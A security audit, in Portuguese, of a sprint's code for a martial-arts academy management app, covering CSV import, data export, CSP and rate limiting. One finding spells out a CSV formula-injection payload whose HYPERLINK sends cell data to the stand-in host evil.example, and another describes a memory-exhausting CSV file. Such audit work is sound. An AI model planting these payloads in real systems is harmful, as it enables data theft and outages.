# Revisões da Sprint 10a

## Segurança

Revisor de segurança independente, revisão **estática** (só leitura de código; nenhum banco, teste ou
servidor rodado). Escopo: `git diff f83c506..HEAD` na `feature/sprint-10a-pilot-ready` (commit
`a2c1b30`), à luz de `CLAUDE.md`, `docs/sprints/SPRINT_10_PLAN.md`,
`docs/sprints/sprint-10/CONTRACT_10A.md` e `docs/SECURITY.md`.

**Resumo:** 0 alto, 2 médios, 6 baixos. Nenhum vazamento entre academias, nenhuma escalada de papel e
nenhuma coluna proibida na exportação foram encontrados. Os dois médios devem ser corrigidos antes do
piloto: (M1) um dono ou admin derruba o processo do servidor com um CSV de 1 MB; (M2) a proteção
contra fórmula do CSV é contornável com vírgula, e o texto vem do formulário público.

### Achados

#### SEG-M1 — Leitor de CSV estoura a memória com um cabeçalho de muitas colunas (DoS do servidor)

- **Onde:** `src/lib/import/csv.ts:123-136` (`parseCsv`), chamado em
  `src/features/students/import-actions.ts:104-105` **antes** do `importTableSchema` (que limita a 100
  colunas) e antes de qualquer limite de tentativas (o do banco só roda depois do parse).
- **Problema:** `parseCsv` expande cada linha de dados para o número de colunas do cabeçalho
  (`headers.map(...)` para cada linha). Não há teto de colunas nem de registros durante o parse; o teto
  de 1 MB é de bytes, não de células.
- **Exploração:** um dono ou admin (de qualquer academia) envia um `.csv` de 1 MB cuja 1ª linha é
  ~900.000 caracteres `;` e, depois, 1.000 linhas com `a`. O cabeçalho vira ~900 mil colunas, e
  `rows` vira 1.000 arrays de 900 mil posições (~7 GB de ponteiros): o Node morre com "heap out of
  memory". Repetível à vontade (nenhum limite antes do parse). Na Vercel com Fluid compute, uma
  instância atende várias requisições ao mesmo tempo: as requisições de **outras academias** naquela
  instância caem junto. Variante mais barata: 1 MB de `\n` gera 1 milhão de registros vazios antes do
  filtro (~100 MB por requisição).
- **Correção:** no próprio `parseCsvRecords`, parar com `CsvError` ao passar de 100 campos num
  registro, de 2.000 caracteres num campo e de `CSV_MAX_ROWS + 1` registros não vazios (contar durante
  a leitura, não depois); só então montar `rows`. Teste unitário com o cabeçalho de 900 mil colunas.

#### SEG-M2 — Injeção de fórmula no CSV contornável com vírgula (Excel em outra localidade)

- **Onde:** `src/lib/export/csv.ts:15` e `:37` (`csvCell`); afeta todos os CSVs da exportação
  (`src/lib/export/academy.ts`), o resultado e o modelo da importação.
- **Problema:** o apóstrofo só protege o **começo** da célula, e a célula só vai entre aspas se tiver
  `;`, aspas ou quebra de linha. Uma célula com vírgula sai sem aspas. O Excel configurado em inglês
  (ou qualquer localidade com `,` de separador de lista) abre o `.csv` separando por vírgula: o texto
  depois da vírgula vira uma célula nova, sem o apóstrofo.
- **Exploração:** sem login, alguém manda pelo site público da academia (`/a/<slug>/interesse`) um
  interessado com o nome `Ana,=HYPERLINK("https://evil.example/?x="&A1,"Clique aqui")` (o esquema do
  formulário aceita vírgula e `=` no nome e na mensagem). O dono exporta os dados; quem abre
  `interessados.csv` num Excel em inglês (o contador, um sócio, o próprio dono com o Windows em
  inglês) vê uma célula de fórmula ativa. O LEIAME promete o contrário ("ganhou um apóstrofo").
- **Correção:** pôr entre aspas também toda célula que tenha `,` (e, por garantia, `\t`), além de `;`,
  aspas e quebras: entre aspas, a célula fica inteira nas duas localidades e começa pelo apóstrofo ou
  por texto. Teste com `a,=1+1` conferindo que a linha não tem `=` logo depois de um separador fora de
  aspas.

#### SEG-B1 — Duas gravações simultâneas da mesma planilha criam alunos duplicados

- **Onde:** `supabase/migrations/20261231000100_pilot_readiness.sql:335` (o conjunto `v_seen` dos
  alunos que já existem é lido) **antes** de `:342` (`for update` no contador da academia).
- **Problema:** em READ COMMITTED, a segunda transação calcula `v_seen` antes de esperar a trava; quando
  a primeira confirma, a segunda segue com a lista velha e grava as mesmas pessoas de novo. Quebra a
  garantia do contrato ("duplicado pulado, nunca sobrescrito", D-S10-5).
- **Cenário:** no dia do piloto, o dono e o admin importam a mesma planilha ao mesmo tempo, ou a pessoa
  repete a importação de 1.000 linhas numa segunda aba porque a primeira demorou. Resultado: todos os
  alunos em dobro, menores com responsáveis em dobro (dado pessoal de menor duplicado, limpeza manual).
- **Correção:** mover o `select ... for update` do contador para antes da leitura de `v_seen` (na
  gravação); a prévia continua sem trava.

#### SEG-B2 — A importação declara todo responsável como "responsável legal", sem a pessoa atestar

- **Onde:** `supabase/migrations/20261231000100_pilot_readiness.sql:453` (`is_legal_guardian` sempre
  `true`).
- **Problema:** no cadastro manual e na conversão do CRM, marcar "responsável legal" é uma escolha
  explícita, e é ela que libera o menor como **ativo** (D-S2-4). Na importação, qualquer linha com nome
  e contato de responsável vira responsável legal, mesmo com parentesco `Avó/Avô` ou `Outro`. O
  contrato pede isso ("como `create_and_link_guardian`"), então não é desvio de implementação: é um
  risco de produto/LGPD a confirmar com o fundador.
- **Cenário:** a planilha do mestre tem a coluna "Responsável" com o nome do tio que leva a criança ao
  treino. O menor entra ativo, e o tio passa a poder ser convidado ao portal como responsável legal
  daquela criança, sem que ninguém tenha afirmado isso.
- **Correção sugerida:** uma caixa na prévia ("Os responsáveis da planilha são os responsáveis legais
  dos menores") que vira um parâmetro da função; sem ela, `is_legal_guardian = false` e o menor entra
  inativo. Ou aceitar o risco registrando em `docs/DECISIONS.md`.

#### SEG-B3 — Limite de corpo das Server Actions subiu para 3 MB em todas as ações

- **Onde:** `next.config.ts:24` (`experimental.serverActions.bodySizeLimit: "3mb"`).
- **Problema:** o limite é global: vale também para as ações sem login (entrar, cadastro, esqueci a
  senha) e para todas as outras. O Next lê e decodifica o corpo antes de a ação conferir o próprio teto.
- **Cenário:** sem login, um script manda em paralelo POSTs de 3 MB para a ação de login; cada um custa
  ~3x mais memória e CPU de parse do que antes. Amplificação modesta, mas gratuita.
- **Correção:** aceitar e registrar, ou (melhor) receber a planilha por um Route Handler próprio da
  importação com teto por rota e voltar as Server Actions para 1 MB. O JSON da confirmação poderia ir
  comprimido ou, mais simples, a confirmação poderia reenviar o arquivo em vez das linhas.

#### SEG-B4 — Janela fixa permite o dobro no virar da hora; só tentativas bem-sucedidas contam

- **Onde:** `supabase/migrations/20261231000100_pilot_readiness.sql:74-83` (`consume_rate_limit`).
- **Problema:** (a) janela fixa: 3 exportações às 10:59 e mais 3 às 11:00 passam (6 em um minuto);
  (b) o `raise` de qualquer erro **depois** do consumo desfaz o incremento, então chamadas que falham no
  fim (por exemplo, uma gravação de importação de 1.000 linhas que estoura uma restrição) não contam e
  podem ser repetidas sem limite, cada uma com o custo inteiro no banco.
- **Cenário:** um admin repete uma gravação pesada que sempre termina em erro; nenhuma conta no balde.
- **Correção:** aceitável para o piloto (documentar). Se quiser fechar: janela deslizante simples (duas
  janelas ponderadas) e, para a gravação, consumir numa transação autônoma ou contar também as falhas.

#### SEG-B5 — CSP sem relatório e com um interruptor por variável de ambiente

- **Onde:** `src/lib/http/csp.ts:71-101`, `src/proxy.ts:149`.
- **Problema:** a política não tem `report-to`/`report-uri`, então nenhuma violação em produção é vista;
  e `CSP_MODE=report-only` troca a política inteira por só-relatório, que sem endpoint de relatório
  equivale a **nenhuma** proteção.
- **Cenário:** alguém liga `CSP_MODE=report-only` na Vercel para investigar um script bloqueado e
  esquece; o app fica sem CSP em produção, em silêncio.
- **Correção:** um endpoint mínimo de relatório (Route Handler que só registra diretiva e URL bloqueada,
  sem dado pessoal) e, no build de produção, avisar ou recusar `CSP_MODE=report-only` fora de uma
  janela controlada. Atualizar `docs/SECURITY.md:231`, que ainda diz que a CSP "ainda não definida".

#### SEG-B6 — `backup-local.mjs` monta a linha de comando sem aspas no Windows

- **Onde:** `scripts/backup-local.mjs:24-29` (`execFileSync("npx", [... "-f", dataFile], { shell: true })`
  no Windows).
- **Problema:** com `shell: true`, o Node junta os argumentos com espaço e entrega ao `cmd.exe` sem
  aspas. O caminho vem de `process.argv[2]` ou do diretório do repositório.
- **Cenário:** o repositório numa pasta com espaço (`C:\Users\Maria Clara\beltflow`): o dump com dados
  pessoais vai para um arquivo `C:\Users\Maria` (fora de `backups/` e do `.gitignore`), e o script
  falha depois. Um caminho com `&` executaria o resto como comando (autoinjeção local, baixo risco).
- **Correção:** chamar `npx.cmd` (ou `process.execPath` com o `supabase` de `node_modules/.bin`) sem
  `shell`, ou pôr `dataFile` entre aspas e recusar caminhos com `"&|<>^%`. O `restore-local.mjs` passa
  só argumentos fixos e não tem o problema.

### O que foi conferido e está correto

**Importação de alunos**
- A academia vem só do slug (`requireAcademy`); nenhum campo do formulário, do arquivo ou do JSON tem
  `academy_id`. `import_students` usa `private.require_role` (dono e admin **com** o guarda da academia
  suspensa), tanto na prévia quanto na gravação; a tela e o layout dão 404 para os outros papéis.
- A prévia (`p_commit = false`) não grava aluno, responsável, vínculo, evento nem `student_imports`: só o
  contador do limite. Todos os `insert` estão dentro de `if v_commit`.
- A gravação revalida **tudo** no banco a partir das linhas que voltam do navegador (nome 2–120, data
  ISO real ≥ 1900 e não futura, e-mail, telefone 10–13 dígitos, situação só `active`/`experimental`,
  faixa e parentesco pelos enums, grau 0–10 só com faixa, responsável completo); adulterar as linhas
  entre a prévia e a confirmação só produz linhas `error`. Chaves desconhecidas são descartadas no Zod e
  ignoradas no banco. A ciência dos dados é a versão do servidor (`DATA_NOTICE_VERSION`).
- Limites: 1 MB no arquivo (conferido duas vezes), 1.000 linhas (no leitor, no Zod e no banco), 100
  colunas e 2.000 caracteres por célula no Zod, 2,5 milhões de caracteres no JSON. Aspas sem fechar
  viram um campo só e são recusadas pelo Zod; o BOM é removido; Windows-1252 cai no segundo decodificador.
  A falha é só a ordem (SEG-M1).
- Regra do menor (D-S2-4): menor sem responsável entra **inativo** (mais estrito que `create_student`);
  responsável pela metade vira erro; adulto ignora as colunas de responsável. Ver SEG-B2.
- Erro do banco nunca sai cru: `dbErrorKey`/`translateDbError` com lista fechada; erro por linha
  traduzido no servidor.

**Exportação**
- Só o dono (`require_unguarded_role` com `owner`, conferido também em `can.exportAcademyData` e no
  layout); membro com vínculo suspenso ou removido é recusado (`actor_role` exige `status = 'active'`).
  Funciona na suspensa, como D-S10-3 manda.
- Todas as subconsultas e junções filtram `academy_id = p_academy_id` (inclusive `student_ranks`,
  `instructors`, `membership_plans`, `belt_levels`, `belt_systems`, aulas e alunos das presenças).
- Nenhuma coluna proibida: sem `photo_path`, `profile_id`, `token_hash`, IP/HMAC dos interessados,
  `*_by`, auth ou snapshots; a segunda trava (`FORBIDDEN_COLUMN`) também filtra objetos aninhados.
- CSRF: só POST, `fromThisSite` (Origin contra o host; `Origin: null` recusa) depois do
  `requireAcademy`; GET só redireciona. Os cookies do Supabase são `SameSite=Lax`.
- Cabeçalhos: `no-store`, `nosniff`, `Content-Disposition` com o slug do banco (CHECK
  `^[a-z0-9](?:[a-z0-9-]{1,46}[a-z0-9])$`, sem aspas nem CRLF possíveis) e nomes fixos dentro do ZIP.
  `?erro=` só aceita chaves da lista fechada.
- Limite de 3 por hora por academia, registrado em `data_exports` (imutável, auditado).

**Fale com a BeltFlow e primeiros passos**
- `support_messages` sem grant nem policy: leitura só por `my_support_messages` (autor, papel ativo na
  academia, filtro `author_id = auth.uid()`) e `platform_support_messages` (só `platform_admins`);
  mudar a situação também só a plataforma. A página `/platform/messages` exige login e
  `isPlatformAdmin` (404 para os outros).
- `page_path` no app vem do `x-beltflow-pathname`, que o proxy sempre sobrescreve, sem query; o banco
  confere o formato (`^/[^?#[:space:]]*$`, até 200). Observação: por RPC direta o próprio autor pode
  escolher o caminho, mas só o da própria mensagem e só no formato aceito (sem impacto).
- Texto livre (corpo, caminho, nome) é renderizado como texto pelo React em todas as telas; nenhum
  `dangerouslySetInnerHTML`, `innerHTML` ou `eval` no diff. Os links de filtro usam `URLSearchParams`.
- Limites: corpo 1–2.000 no Zod e no banco, 10 por hora por pessoa.
- `academy_onboarding` e `dismiss_onboarding`: dono e admin, a dispensa grava `auth.uid()`; a policy de
  `onboarding_dismissals` só mostra a linha da própria pessoa.

**CSP**
- Nonce de 16 bytes de `crypto.getRandomValues` por requisição; `x-nonce` e a CSP do cabeçalho da
  requisição são sempre sobrescritos no proxy (e `content-security-policy-report-only` do cliente é
  apagado); `NextResponse.next({ request })` repassa os cabeçalhos. Produção: `script-src 'self'
  'nonce-…' 'strict-dynamic'` sem `unsafe-eval`/`unsafe-inline`, `object-src 'none'`, `base-uri 'self'`,
  `form-action 'self'`, `frame-ancestors 'none'` (coerente com o `X-Frame-Options: DENY` do
  `next.config.ts`; nenhum cabeçalho duplicado ou conflitante). `force-dynamic` no layout raiz garante o
  nonce em toda página; o Zod `jitless` evita o `Function("")`.
- `style-src 'unsafe-inline'`: aceitável; sem injeção de HTML (React escapa tudo), não há como injetar
  `<style>`; o risco residual (exfiltração por seletor CSS) depende de uma injeção que não existe hoje.
- Sem CSP: só os PDFs e o ZIP (`isFileRoute`, regex ancorada); são gerados pelo servidor, com
  `nosniff`, e não são HTML.

**Limite de tentativas e convites**
- `private.action_rate_limits` sem grant (nem `service_role`); `consume_rate_limit` só por funções
  `SECURITY DEFINER` com `search_path = ''`; upsert atômico (`on conflict do update ... returning`), sem
  corrida; chaves certas (academia para importar, exportar e convites; pessoa para mensagens).
- `create_invitation` e `create_portal_invitation`: comparei com
  `20261230000200_academy_write_guard.sql` e `20261226000300_portal_review_fixes.sql`; o corpo é
  idêntico, só com o consumo do limite depois da checagem de papel e do guarda. Os grants ficam
  (`create or replace`). `audit_action_text` também é idêntico ao de `20261226000100_portal.sql` mais
  os dois casos novos.
- As funções novas perdem `execute` de `public`/`anon` uma a uma; o `public_site` do `anon` não é tocado.

**Erros e scripts**
- `onRequestError` só registra digest, método, rota (o arquivo, não o caminho concreto), tipo, nome da
  classe e o slug da academia, cada um filtrado por regex; nunca a mensagem, a pilha, a query, o corpo,
  cabeçalhos ou cookies. A tela mostra só o digest validado. Observação: o próprio Next continua
  escrevendo o erro completo no log do servidor; hoje as mensagens lançadas pelo código são constantes
  (nenhum `throw` de erro bruto do banco), mas isso precisa continuar assim.
- `backup-local`/`restore-local`: o CLI instalado (`supabase` 3.x) faz `db dump` e `db reset` no banco
  **local** por padrão (nuvem só com `--remote`); `psql` roda por `execFileSync` sem shell e só no
  container local; `restore` exige `--yes` e a mesma migration; `/backups/` está no `.gitignore`.

### Notas fora de segurança (para a revisão de código)
- A mensagem `import_enrolled_on_invalid` diz "nem no futuro", mas o banco só recusa data de matrícula
  antes do nascimento.
- A importação cria um responsável novo mesmo quando a academia já tem um com o mesmo e-mail (a
  deduplicação é só dentro do arquivo).
